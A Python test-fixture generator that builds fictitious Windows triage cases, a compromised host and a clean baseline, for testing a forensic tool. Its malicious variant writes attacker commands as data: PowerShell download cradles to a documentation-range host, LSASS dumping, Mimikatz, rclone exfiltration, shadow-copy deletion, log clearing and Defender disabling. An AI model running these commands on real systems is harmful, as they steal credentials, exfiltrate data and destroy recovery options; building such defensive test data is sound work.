"""Synthetic WinTriage case generator (tests, demo report). All data is fictitious; IPs are RFC 5737 documentation ranges."""

from __future__ import annotations

import base64
import csv
import hashlib
import json
import sqlite3
import struct
from datetime import UTC, datetime, timedelta
from pathlib import Path

T0 = datetime(2026, 12, 1, 10, 0, 0, tzinfo=UTC)  # collection time
ALICE_SID = "S-1-5-21-1111-2222-3333-1001"
BOB_SID = "S-1-5-21-1111-2222-3333-1002"
C2 = "203.0.113.50"
BRUTE_IP = "203.0.113.9"


def iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.0000000Z")


def ps_enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def write_csv(path: Path, columns: list[str], rows: list[dict]) -> None:
    """Mimics PowerShell 5.1 Export-Csv -Encoding UTF8 (BOM, every field quoted)."""
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8-sig", newline="") as fh:
        w = csv.writer(fh, quoting=csv.QUOTE_ALL)
        w.writerow(columns)
        for r in rows:
            w.writerow([r.get(c, "") for c in columns])


def _filetime(dt: datetime) -> int:
    return int((dt - datetime(1601, 1, 1, tzinfo=UTC)).total_seconds() * 10_000_000)


def _webkit(dt: datetime) -> int:
    return int((dt - datetime(1601, 1, 1, tzinfo=UTC)).total_seconds() * 1_000_000)


PROC_COLS = ["pid", "ppid", "parent_name", "name", "path", "command_line", "user", "session_id", "start_utc", "threads", "handles",
             "sha256", "sig_status", "signer"]


def _proc(pid, ppid, parent, name, path, cmd, user="NT AUTHORITY\\SYSTEM", start=None, sig="Valid",
          signer="CN=Microsoft Windows, O=Microsoft Corporation") -> dict:
    return {"pid": pid, "ppid": ppid, "parent_name": parent, "name": name, "path": path, "command_line": cmd, "user": user,
            "session_id": 0, "start_utc": iso(start or T0 - timedelta(days=3)), "threads": 4, "handles": 100,
            "sha256": hashlib.sha256(path.encode()).hexdigest().upper(), "sig_status": sig, "signer": signer if sig == "Valid" else ""}


def build_case(base: Path, malicious: bool = True, name: str | None = None) -> Path:
    root = base / (name or ("WS01_DEMO-001_20261201T100000Z" if malicious else "WS02_BASELINE_20261201T100000Z"))
    V = root / "Volatile"
    host = "WS01" if malicious else "WS02"
    root.mkdir(parents=True)

    # ---------------------------------------------------------------- processes
    procs = [
        _proc(4, 0, "", "System", "", ""),
        _proc(388, 4, "System", "smss.exe", "C:\\Windows\\System32\\smss.exe", "\\SystemRoot\\System32\\smss.exe"),
        _proc(512, 504, "", "csrss.exe", "C:\\Windows\\System32\\csrss.exe", "%SystemRoot%\\system32\\csrss.exe"),
        _proc(600, 504, "", "wininit.exe", "C:\\Windows\\System32\\wininit.exe", "wininit.exe"),
        _proc(640, 600, "wininit.exe", "services.exe", "C:\\Windows\\System32\\services.exe", "C:\\Windows\\system32\\services.exe"),
        _proc(652, 600, "wininit.exe", "lsass.exe", "C:\\Windows\\System32\\lsass.exe", "C:\\Windows\\system32\\lsass.exe"),
        _proc(800, 640, "services.exe", "svchost.exe", "C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k DcomLaunch"),
        _proc(2400, 2380, "", "explorer.exe", "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", user=f"{host}\\alice", sig="Valid"),
        _proc(3100, 2400, "explorer.exe", "chrome.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
              "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\"", user=f"{host}\\alice", signer="CN=Google LLC"),
        _proc(3200, 2400, "explorer.exe", "OneDrive.exe", "C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe",
              "OneDrive.exe /background", user=f"{host}\\alice"),
    ]
    if malicious:
        enc = ps_enc(f"IEX (New-Object Net.WebClient).DownloadString('http://{C2}/stage2.ps1')")
        procs += [
            _proc(4100, 2400, "explorer.exe", "WINWORD.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                  "WINWORD.EXE /n C:\\Users\\alice\\Downloads\\Invoice_2026.docm", user=f"{host}\\alice", start=T0 - timedelta(hours=26)),
            _proc(4200, 4100, "WINWORD.EXE", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                  f"powershell.exe -nop -w hidden -enc {enc}", user=f"{host}\\alice", start=T0 - timedelta(hours=26)),
            _proc(4300, 2400, "explorer.exe", "svchost.exe", "C:\\Users\\Public\\svchost.exe", "C:\\Users\\Public\\svchost.exe -k netsvcs",
                  user=f"{host}\\alice", sig="NotSigned", start=T0 - timedelta(hours=25)),
            _proc(4400, 640, "services.exe", "scvhost.exe", "C:\\Windows\\scvhost.exe", "C:\\Windows\\scvhost.exe", sig="NotSigned",
                  start=T0 - timedelta(hours=24)),
            _proc(4500, 1800, "w3wp.exe", "cmd.exe", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami /all", user="IIS APPPOOL\\DefaultAppPool",
                  start=T0 - timedelta(hours=20)),
            _proc(1800, 640, "services.exe", "w3wp.exe", "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "w3wp.exe -ap DefaultAppPool"),
            _proc(4600, 4200, "powershell.exe", "rundll32.exe", "C:\\Windows\\System32\\rundll32.exe",
                  "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 652 C:\\Users\\Public\\l.dmp full", start=T0 - timedelta(hours=19)),
            _proc(4700, 4200, "powershell.exe", "rclone.exe", "C:\\Users\\alice\\AppData\\Roaming\\rc\\rclone.exe",
                  "rclone.exe copy C:\\Finance mega:loot", user=f"{host}\\alice", sig="NotSigned", start=T0 - timedelta(hours=3)),
            _proc(4800, 640, "services.exe", "AnyDesk.exe", "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe", "AnyDesk.exe --service",
                  signer="CN=philandro Software GmbH"),
        ]
    write_csv(V / "processes.csv", PROC_COLS, procs)
    write_csv(V / "network/tcp_connections.csv",
              ["local_address", "local_port", "remote_address", "remote_port", "state", "pid", "process", "creation_utc"],
              [{"local_address": "10.0.0.5", "local_port": 50001, "remote_address": "142.250.1.1", "remote_port": 443,
                "state": "Established", "pid": 3100, "process": "chrome", "creation_utc": iso(T0)},
               {"local_address": "0.0.0.0", "local_port": 135, "remote_address": "0.0.0.0", "remote_port": 0, "state": "Listen", "pid": 800,
                "process": "svchost", "creation_utc": iso(T0)}]
              + ([{"local_address": "10.0.0.5", "local_port": 50002, "remote_address": C2, "remote_port": 443, "state": "Established",
                   "pid": 4200, "process": "powershell", "creation_utc": iso(T0 - timedelta(hours=26))},
                  {"local_address": "10.0.0.5", "local_port": 50003, "remote_address": "198.51.100.7", "remote_port": 4444,
                   "state": "Established", "pid": 4700, "process": "rclone", "creation_utc": iso(T0 - timedelta(hours=3))},
                  {"local_address": "0.0.0.0", "local_port": 8443, "remote_address": "0.0.0.0", "remote_port": 0, "state": "Listen",
                   "pid": 4300, "process": "svchost", "creation_utc": iso(T0 - timedelta(hours=25))}] if malicious else []))
    write_csv(V / "network/dns_cache.csv", ["entry", "name", "type", "status", "section", "ttl", "data"],
              [{"entry": "www.google.com", "name": "www.google.com", "type": "A", "data": "142.250.1.1"}]
              + ([{"entry": "fancy-cat-42.ngrok-free.app", "name": "fancy-cat-42.ngrok-free.app", "type": "A", "data": "198.51.100.20"}]
                 if malicious else []))
    (V / "network/portproxy.txt").write_text(
        "# command: netsh.exe interface portproxy show all\n# exit_code: 0\n"
        + ("\nListen on ipv4:             Connect to ipv4:\n\nAddress         Port        Address         Port\n"
           "--------------- ----------  --------------- ----------\n0.0.0.0         3390        10.0.0.20       3389\n" if malicious else ""),
        encoding="utf-8")

    # ---------------------------------------------------------------- services / drivers
    svc_cols = ["name", "display_name", "state", "start_mode", "account", "pid", "path_name", "image_path", "unquoted_with_space",
                "sha256", "sig_status", "signer", "service_dll", "dll_sha256", "dll_sig_status", "dll_signer", "description"]
    services = [{"name": "WinDefend", "display_name": "Microsoft Defender Antivirus Service", "state": "Running", "start_mode": "Auto",
                 "account": "LocalSystem", "path_name": "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe\"",
                 "image_path": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", "unquoted_with_space": "False",
                 "sig_status": "Valid", "signer": "CN=Microsoft Corporation"},
                {"name": "Dnscache", "display_name": "DNS Client", "state": "Running", "start_mode": "Auto", "account": "NT AUTHORITY\\NetworkService",
                 "path_name": "C:\\Windows\\system32\\svchost.exe -k NetworkService", "image_path": "C:\\Windows\\system32\\svchost.exe",
                 "unquoted_with_space": "False", "sig_status": "Valid", "signer": "CN=Microsoft Windows",
                 "service_dll": "C:\\Windows\\System32\\dnsrslvr.dll", "dll_sig_status": "Valid"}]
    if malicious:
        services += [
            {"name": "UpdaterSvc", "display_name": "Windows Update Helper", "state": "Running", "start_mode": "Auto", "account": "LocalSystem",
             "path_name": "C:\\ProgramData\\upd\\svc.exe", "image_path": "C:\\ProgramData\\upd\\svc.exe", "unquoted_with_space": "False",
             "sig_status": "NotSigned"},
            {"name": "PSEXESVC2", "display_name": "PSEXESVC2", "state": "Stopped", "start_mode": "Manual", "account": "LocalSystem",
             "path_name": f"%COMSPEC% /c powershell -nop -enc {ps_enc('Invoke-Mimikatz -DumpCreds')}", "image_path": "%COMSPEC%",
             "unquoted_with_space": "False", "sig_status": ""},
            {"name": "VendorAgent", "display_name": "Vendor Agent", "state": "Running", "start_mode": "Auto", "account": "LocalSystem",
             "path_name": "C:\\Program Files\\Vendor Agent\\agent.exe -service", "image_path": "C:\\Program Files\\Vendor Agent\\agent.exe",
             "unquoted_with_space": "True", "sig_status": "Valid", "signer": "CN=Vendor Inc"},
            {"name": "NetSvcX", "display_name": "Network Helper", "state": "Running", "start_mode": "Auto", "account": "LocalSystem",
             "path_name": "C:\\Windows\\system32\\svchost.exe -k netsvcs", "image_path": "C:\\Windows\\system32\\svchost.exe",
             "unquoted_with_space": "False", "sig_status": "Valid", "signer": "CN=Microsoft Windows",
             "service_dll": "C:\\Users\\Public\\netsvcx.dll", "dll_sig_status": "NotSigned"},
        ]
    write_csv(V / "services.csv", svc_cols, services)
    write_csv(V / "services_registry.csv", ["name", "image_path", "type", "start", "object_name", "service_dll", "in_scm"],
              [{"name": "WinDefend", "image_path": "x", "type": 16, "start": 2, "in_scm": "True"}]
              + ([{"name": "GhostSvc", "image_path": "C:\\Windows\\Temp\\ghost.exe", "type": 16, "start": 2, "object_name": "LocalSystem",
                   "in_scm": "False"}] if malicious else []))
    drv_cols = ["name", "display_name", "state", "start_mode", "service_type", "path", "sha256", "sig_status", "signer"]
    drivers = [{"name": "disk", "state": "Running", "path": "C:\\Windows\\system32\\drivers\\disk.sys", "sig_status": "Valid",
                "signer": "CN=Microsoft Windows"}]
    if malicious:
        drivers += [{"name": "RTCore64", "state": "Running", "path": "C:\\Windows\\System32\\drivers\\RTCore64.sys", "sig_status": "Valid",
                     "signer": "CN=Micro-Star International"},
                    {"name": "kbd_flt", "state": "Running", "path": "C:\\Users\\Public\\kbdflt.sys", "sig_status": "NotSigned"}]
    write_csv(V / "drivers.csv", drv_cols, drivers)

    # ---------------------------------------------------------------- scheduled tasks
    task_cols = ["task_path", "task_name", "state", "author", "run_as", "run_level", "hidden", "actions", "triggers", "registered",
                 "last_run", "next_run", "last_result", "uri"]
    tasks = [{"task_path": "\\Microsoft\\Windows\\Defrag\\", "task_name": "ScheduledDefrag", "state": "Ready", "author": "Microsoft Corporation",
              "run_as": "SYSTEM", "hidden": "False", "actions": "%windir%\\system32\\defrag.exe -c -h -o -$", "registered": ""}]
    if malicious:
        tasks.append({"task_path": "\\", "task_name": "OneDriveUpdate", "state": "Ready", "author": "", "run_as": "SYSTEM", "hidden": "True",
                      "actions": f"C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe -enc {ps_enc('whoami')}",
                      "registered": iso(T0 - timedelta(hours=24))})
    write_csv(V / "scheduled_tasks.csv", task_cols, tasks)
    tdir = root / "Disk/C/Windows/System32/Tasks"
    _task_xml(tdir / "Microsoft/Windows/Defrag/ScheduledDefrag", "Microsoft Corporation", "%windir%\\system32\\defrag.exe", "-c -h -o -$",
              "S-1-5-18", "")
    if malicious:
        _task_xml(tdir / "OneDriveUpdate", "", "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe", "", "S-1-5-18", iso(T0 - timedelta(hours=24)))
        _task_xml(tdir / "Microsoft/Windows/UpdateOrchestrator/SvcHelper", "Microsoft Corporation",
                  "C:\\ProgramData\\upd\\svc.exe", "--run", "S-1-5-18", iso(T0 - timedelta(hours=23)))

    # ---------------------------------------------------------------- WMI / autoruns
    wmi = [{"namespace": "root\\subscription", "base_class": "__EventConsumer", "class": "NTEventLogEventConsumer",
            "name": "SCM Event Log Consumer", "creator_sid": "S-1-5-32-544", "details": "Name=SCM Event Log Consumer"}]
    if malicious:
        wmi += [{"namespace": "root\\subscription", "base_class": "__EventConsumer", "class": "CommandLineEventConsumer", "name": "SysUpd",
                 "creator_sid": "S-1-5-21-1111-2222-3333-500",
                 "details": "Name=SysUpd || CommandLineTemplate=powershell.exe -w hidden -c IEX(iwr http://203.0.113.50/w.ps1)"},
                {"namespace": "root\\subscription", "base_class": "__EventFilter", "class": "__EventFilter", "name": "SysUpdFilter",
                 "details": "Query=SELECT * FROM __InstanceModificationEvent WITHIN 60"}]
    write_csv(V / "wmi_persistence.csv", ["namespace", "base_class", "class", "name", "creator_sid", "details"], wmi)
    ar_cols = ["location", "hive", "key", "value", "data"]
    run = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
    autoruns = [
        {"location": run, "hive": "HKLM", "key": f"HKEY_LOCAL_MACHINE\\{run}", "value": "SecurityHealth",
         "data": "%windir%\\system32\\SecurityHealthSystray.exe"},
        {"location": "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "hive": "HKLM", "key": "HKLM\\...\\Winlogon", "value": "Shell",
         "data": "explorer.exe" if not malicious else "explorer.exe, C:\\ProgramData\\upd\\shell.exe"},
        {"location": "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "hive": "HKLM", "key": "HKLM\\...\\Winlogon", "value": "Userinit",
         "data": "C:\\Windows\\system32\\userinit.exe,"},
        {"location": "SYSTEM\\CurrentControlSet\\Control\\Lsa", "hive": "HKLM", "key": "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa",
         "value": "Security Packages", "data": "\"\"" if not malicious else "kerberos;msv1_0;mimilib"},
        {"location": "SYSTEM\\CurrentControlSet\\Control\\Session Manager", "hive": "HKLM", "key": "HKLM\\...\\Session Manager",
         "value": "BootExecute", "data": "autocheck autochk *"},
    ]
    if malicious:
        autoruns += [
            {"location": run, "hive": ALICE_SID, "key": f"HKEY_USERS\\{ALICE_SID}\\{run}", "value": "Updater",
             "data": "\"C:\\Users\\alice\\AppData\\Roaming\\upd.exe\" /silent"},
            {"location": "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options", "hive": "HKLM",
             "key": "HKLM\\...\\Image File Execution Options\\sethc.exe", "value": "Debugger", "data": "C:\\Windows\\System32\\cmd.exe"},
        ]
    write_csv(V / "autoruns_registry.csv", ar_cols, autoruns)
    write_csv(V / "autoruns_startup_folders.csv", ["scope", "path", "size", "created_utc", "modified_utc", "sha256", "sig_status", "signer"],
              [{"scope": "alice", "path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\desktop.ini"}]
              + ([{"scope": "alice", "path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\run.vbs",
                   "size": 512, "created_utc": iso(T0 - timedelta(hours=25)), "sig_status": "UnknownError"}] if malicious else []))

    # ---------------------------------------------------------------- accounts
    users = [{"name": "Administrator", "sid": "S-1-5-21-1111-2222-3333-500", "enabled": "False", "password_last_set": iso(T0 - timedelta(days=400)),
              "password_required": "True"},
             {"name": "Guest", "sid": "S-1-5-21-1111-2222-3333-501", "enabled": "True" if malicious else "False", "password_required": "False"},
             {"name": "alice", "sid": ALICE_SID, "enabled": "True", "password_last_set": iso(T0 - timedelta(days=120)), "password_required": "True"}]
    members = [{"group": "Administrators", "group_sid": "S-1-5-32-544", "member": f"{host}\\Administrator",
                "member_sid": "S-1-5-21-1111-2222-3333-500", "object_class": "User", "source": "Local"},
               {"group": "Administrators", "group_sid": "S-1-5-32-544", "member": "CORP\\Domain Admins",
                "member_sid": "S-1-5-21-9-9-9-512", "object_class": "Group", "source": "ActiveDirectory"}]
    if malicious:
        users.append({"name": "svc_backup", "sid": "S-1-5-21-1111-2222-3333-1005", "enabled": "True",
                      "password_last_set": iso(T0 - timedelta(hours=22)), "password_required": "True"})
        members.append({"group": "Administrators", "group_sid": "S-1-5-32-544", "member": f"{host}\\svc_backup",
                        "member_sid": "S-1-5-21-1111-2222-3333-1005", "object_class": "User", "source": "Local"})
    write_csv(V / "accounts/local_users.csv", ["name", "sid", "enabled", "last_logon_utc", "password_last_set", "password_expires",
                                               "password_required", "account_expires", "description", "source"], users)
    write_csv(V / "accounts/local_group_members.csv", ["group", "group_sid", "member", "member_sid", "object_class", "source"], members)
    write_csv(V / "sessions/logon_sessions.csv", ["logon_id", "domain", "user", "logon_type", "logon_type_name", "auth_package", "start_utc"],
              [{"logon_id": "999", "domain": host, "user": "alice", "logon_type": "2", "logon_type_name": "Interactive",
                "auth_package": "Negotiate", "start_utc": iso(T0 - timedelta(hours=27))}])

    # ---------------------------------------------------------------- defender / firewall / software
    (V / "defender").mkdir(parents=True, exist_ok=True)
    (V / "defender/computer_status.json").write_text(json.dumps({
        "AMRunningMode": "Normal", "AntivirusEnabled": True, "RealTimeProtectionEnabled": not malicious,
        "IsTamperProtected": not malicious, "AntivirusSignatureLastUpdated": iso(T0 - timedelta(days=1))}), encoding="utf-8")
    (V / "defender/preferences.json").write_text(json.dumps({"DisableRealtimeMonitoring": malicious}), encoding="utf-8")
    write_csv(V / "defender/exclusions.csv", ["source", "type", "value"],
              [{"source": "Get-MpPreference", "type": "ExclusionPath", "value": "C:\\Users\\Public"},
               {"source": "Get-MpPreference", "type": "ExclusionPath", "value": "D:\\Builds\\Cache"}] if malicious else [])
    write_csv(V / "defender/detections.csv", ["detection_id", "threat_id", "detected_utc", "last_threat_utc", "process", "user", "resources",
                                              "action_success", "status_id"],
              [{"detection_id": "{D1}", "threat_id": "2147725325", "detected_utc": iso(T0 - timedelta(hours=26)),
                "process": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "user": f"{host}\\alice",
                "resources": "file:_C:\\Users\\alice\\Downloads\\Invoice_2026.docm", "action_success": "True"}] if malicious else [])
    write_csv(V / "defender/threats.csv", ["threat_id", "name", "severity_id", "category_id", "active", "resources"],
              [{"threat_id": "2147725325", "name": "TrojanDownloader:O97M/Emotet.SS!MTB"}] if malicious else [])
    write_csv(V / "firewall/profiles.csv", ["name", "enabled", "default_inbound", "default_outbound", "log_file", "log_allowed", "log_blocked", "notify"],
              [{"name": "Domain", "enabled": "True"}, {"name": "Private", "enabled": "True"},
               {"name": "Public", "enabled": "False" if malicious else "True"}])
    write_csv(V / "software/installed_software.csv", ["hive", "key", "name", "version", "publisher", "install_date", "install_location",
                                                      "install_source", "uninstall_string"],
              [{"hive": "HKLM", "name": "7-Zip 24.08 (x64)", "version": "24.08", "publisher": "Igor Pavlov", "install_date": "20260310"},
               {"hive": "HKLM", "name": "Google Chrome", "version": "131.0", "publisher": "Google LLC", "install_date": "20260101"}]
              + ([{"hive": "HKLM", "name": "AnyDesk", "version": "9.0.1", "publisher": "AnyDesk Software GmbH", "install_date": "20261130"}]
                 if malicious else []))
    etc = root / "Disk/C/Windows/System32/drivers/etc"
    etc.mkdir(parents=True)
    (etc / "hosts").write_text("# Copyright (c) 1993-2009 Microsoft Corp.\n#\n# 127.0.0.1 localhost\n"
                               + ("0.0.0.0 wdcp.microsoft.com\n0.0.0.0 definitionupdates.microsoft.com\n" if malicious else ""), encoding="utf-8")

    # ---------------------------------------------------------------- user activity
    psrl = root / "Users/alice/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
    psrl.parent.mkdir(parents=True)
    lines = ["Get-Process", "cd C:\\Projects", "git status"]
    if malicious:
        lines += ["whoami /all", f"IEX (New-Object Net.WebClient).DownloadString('http://{C2}/x.ps1')", "net user svc_backup P@ssw0rd! /add",
                  "net localgroup administrators svc_backup /add", "vssadmin delete shadows /all /quiet",
                  "Set-MpPreference -DisableRealtimeMonitoring $true", "wevtutil cl Security"]
    psrl.write_text("\n".join(lines) + "\n", encoding="utf-8")
    _chrome(root / "Users/alice/AppData/Local/Google/Chrome/User Data/Default/History", malicious)
    _firefox(root / "Users/alice/AppData/Roaming/Mozilla/Firefox/Profiles/abcd.default-release/places.sqlite", malicious)
    if malicious:
        rb = root / f"Disk/C/$Recycle.Bin/{ALICE_SID}"
        rb.mkdir(parents=True)
        (rb / "$IAB12CD.exe").write_bytes(_recycle_v2("C:\\Users\\alice\\Desktop\\tool.exe", 4096, T0 - timedelta(hours=2)))
        (rb / "$IZZ99XY.txt").write_bytes(_recycle_v2("C:\\Users\\alice\\Desktop\\notes.txt", 12, T0 - timedelta(hours=1)))

    # ---------------------------------------------------------------- metadata
    (root / "host_info.json").write_text(json.dumps({
        "tool": "WinTriage", "tool_version": "1.0.0", "case_id": "DEMO-001" if malicious else "BASELINE", "examiner": "Demo Examiner",
        "profile": "Full", "collection_start_utc": iso(T0), "collection_end_utc": iso(T0 + timedelta(minutes=14)), "hostname": host,
        "domain": "corp.example", "os_caption": "Microsoft Windows 11 Enterprise", "os_build": "22631", "timezone_id": "UTC",
        "timezone_utc_offset": "00:00:00", "last_boot_utc": iso(T0 - timedelta(days=3)),
        "user_profiles": [{"name": "alice", "sid": ALICE_SID, "kind": "User"}, {"name": "bob", "sid": BOB_SID, "kind": "User"}]}, indent=1),
        encoding="utf-8")
    (root / "collection_log.jsonl").write_text(json.dumps({"ts_utc": iso(T0), "level": "INFO", "event": "run_start"}) + "\n", encoding="utf-8")
    write_manifest(root, failed=[("srum", "C:\\Windows\\System32\\sru\\SRUDB.dat", "copy: sharing violation | vss: disabled | raw: disabled")])
    return root


def write_manifest(root: Path, failed: list[tuple[str, str, str]] = ()) -> None:
    cols = ["artifact_id", "category", "source_path", "dest_path", "size", "sha256", "md5", "created_utc", "modified_utc", "accessed_utc",
            "entry_modified_utc", "method", "status", "error", "note", "collected_utc"]
    rows = []
    for p in sorted(root.rglob("*")):
        if not p.is_file() or p.name in ("manifest.csv", "collection_log.jsonl", "host_info.json", "report.html"):
            continue
        rel = str(p.relative_to(root)).replace("/", "\\")
        data = p.read_bytes()
        rows.append({"artifact_id": "demo", "category": "Demo", "source_path": "C:\\" + rel, "dest_path": rel, "size": len(data),
                     "sha256": hashlib.sha256(data).hexdigest().upper(), "md5": hashlib.md5(data).hexdigest().upper(),  # noqa: S324
                     "method": "copy", "status": "collected", "collected_utc": iso(T0)})
    for aid, src, err in failed:
        rows.append({"artifact_id": aid, "category": "Execution", "source_path": src, "status": "failed", "error": err, "size": -1})
    with (root / "manifest.csv").open("w", encoding="utf-8", newline="") as fh:
        w = csv.writer(fh)
        w.writerow(cols)
        for r in rows:
            w.writerow([r.get(c, "") for c in cols])


def _task_xml(path: Path, author: str, command: str, args: str, user: str, date: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    xml = (f'<?xml version="1.0" encoding="UTF-16"?>\n<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
           f"<RegistrationInfo><Date>{date}</Date><Author>{author}</Author></RegistrationInfo>"
           f"<Principals><Principal id=\"Author\"><UserId>{user}</UserId></Principal></Principals>"
           f"<Settings><Hidden>false</Hidden></Settings><Actions Context=\"Author\"><Exec><Command>{command}</Command>"
           f"<Arguments>{args}</Arguments></Exec></Actions></Task>")
    path.write_bytes(b"\xff\xfe" + xml.encode("utf-16-le"))


def _recycle_v2(original: str, size: int, when: datetime) -> bytes:
    name = (original + "\x00").encode("utf-16-le")
    return struct.pack("<qqqi", 2, size, _filetime(when), len(name) // 2) + name


def _chrome(path: Path, malicious: bool) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    con = sqlite3.connect(path)
    con.executescript("""
        CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER);
        CREATE TABLE downloads(id INTEGER PRIMARY KEY, target_path TEXT, start_time INTEGER, total_bytes INTEGER, mime_type TEXT, referrer TEXT);
        CREATE TABLE downloads_url_chains(id INTEGER, chain_index INTEGER, url TEXT);""")
    con.execute("INSERT INTO urls VALUES (1,'https://www.google.com/search?q=quarterly+report','Google',3,?)", (_webkit(T0 - timedelta(days=2)),))
    con.execute("INSERT INTO urls VALUES (2,'https://github.com/','GitHub',10,?)", (_webkit(T0 - timedelta(days=1)),))
    con.execute("INSERT INTO downloads VALUES (1,'C:\\Users\\alice\\Downloads\\report.pdf',?,120000,'application/pdf','')",
                (_webkit(T0 - timedelta(days=2)),))
    con.execute("INSERT INTO downloads_url_chains VALUES (1,0,'https://intranet.corp.example/report.pdf')")
    if malicious:
        con.execute("INSERT INTO urls VALUES (3,'https://pastebin.com/raw/Xy12Ab','',1,?)", (_webkit(T0 - timedelta(hours=26)),))
        con.execute("INSERT INTO downloads VALUES (2,'C:\\Users\\alice\\Downloads\\Invoice_2026.docm',?,48000,'application/msword','')",
                    (_webkit(T0 - timedelta(hours=26, minutes=5)),))
        con.execute(f"INSERT INTO downloads_url_chains VALUES (2,0,'http://{C2}/Invoice_2026.docm')")
        con.execute("INSERT INTO downloads VALUES (3,'C:\\Users\\alice\\Downloads\\tools.zip',?,900000,'application/zip','')",
                    (_webkit(T0 - timedelta(hours=4)),))
        con.execute("INSERT INTO downloads_url_chains VALUES (3,0,'https://github.com/example/tools/releases/tools.zip')")
    con.commit()
    con.close()


def _firefox(path: Path, malicious: bool) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    con = sqlite3.connect(path)
    con.executescript("""
        CREATE TABLE moz_places(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_date INTEGER);
        CREATE TABLE moz_anno_attributes(id INTEGER PRIMARY KEY, name TEXT);
        CREATE TABLE moz_annos(id INTEGER PRIMARY KEY, place_id INTEGER, anno_attribute_id INTEGER, content TEXT, dateAdded INTEGER);
        INSERT INTO moz_anno_attributes VALUES (1,'downloads/destinationFileURI');""")
    us = int((T0 - timedelta(days=5) - datetime(1970, 1, 1, tzinfo=UTC)).total_seconds() * 1_000_000)
    con.execute("INSERT INTO moz_places VALUES (1,'https://www.mozilla.org/','Mozilla',1,?)", (us,))
    if malicious:
        us2 = int((T0 - timedelta(hours=5) - datetime(1970, 1, 1, tzinfo=UTC)).total_seconds() * 1_000_000)
        con.execute("INSERT INTO moz_places VALUES (2,'https://transfer.sh/abc/payload.ps1','',1,?)", (us2,))
        con.execute("INSERT INTO moz_annos VALUES (1,2,1,'file:///C:/Users/alice/Downloads/payload.ps1',?)", (us2,))
    con.commit()
    con.close()


# ---------------------------------------------------------------- EZ Tools output (for event/execution analysis)

def build_ez_dir(base: Path) -> Path:
    ez = base / "ez_output"
    ez.mkdir(parents=True)
    rows = []

    def ev(eid: int, channel: str, t: datetime, data: dict, exe: str = "") -> None:
        payload = {"EventData": {"Data": [{"@Name": k, "#text": str(v)} for k, v in data.items()]}}
        rows.append({"RecordNumber": len(rows) + 1, "EventId": eid, "TimeCreated": t.strftime("%Y-%m-%d %H:%M:%S.0000000"),
                     "Channel": channel, "Computer": "WS01.corp.example", "Payload": json.dumps(payload), "ExecutableInfo": exe})

    base_t = T0 - timedelta(hours=30)
    for i in range(14):
        ev(4625, "Security", base_t + timedelta(seconds=20 * i), {"TargetUserName": "administrator", "IpAddress": BRUTE_IP, "LogonType": 10})
    ev(4624, "Security", base_t + timedelta(minutes=6), {"TargetUserName": "alice", "TargetDomainName": "WS01", "IpAddress": BRUTE_IP,
                                                          "LogonType": 10, "AuthenticationPackageName": "Negotiate"})
    ev(4624, "Security", base_t + timedelta(minutes=7), {"TargetUserName": "bob", "TargetDomainName": "CORP", "IpAddress": "10.0.0.8", "LogonType": 3})
    ev(4720, "Security", T0 - timedelta(hours=22), {"TargetUserName": "svc_backup", "TargetDomainName": "WS01", "SubjectUserName": "alice"})
    ev(4732, "Security", T0 - timedelta(hours=22), {"MemberSid": "S-1-5-21-1111-2222-3333-1005", "TargetUserName": "Administrators",
                                                     "TargetSid": "S-1-5-32-544", "SubjectUserName": "alice"})
    ev(7045, "System", T0 - timedelta(hours=21), {"ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe", "AccountName": "LocalSystem"})
    ev(7045, "System", T0 - timedelta(hours=21), {"ServiceName": "x9", "ImagePath": f"%COMSPEC% /c powershell -nop -enc {ps_enc('whoami')}",
                                                  "AccountName": "LocalSystem"})
    ev(4104, "Microsoft-Windows-PowerShell/Operational", T0 - timedelta(hours=19),
       {"ScriptBlockText": "Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'", "ScriptBlockId": "0f8a2b4c-1111-2222-3333-444455556666"})
    ev(4688, "Security", T0 - timedelta(hours=19), {"NewProcessName": "C:\\Windows\\System32\\cmd.exe",
                                                    "CommandLine": "cmd.exe /c vssadmin delete shadows /all /quiet",
                                                    "ParentProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"})
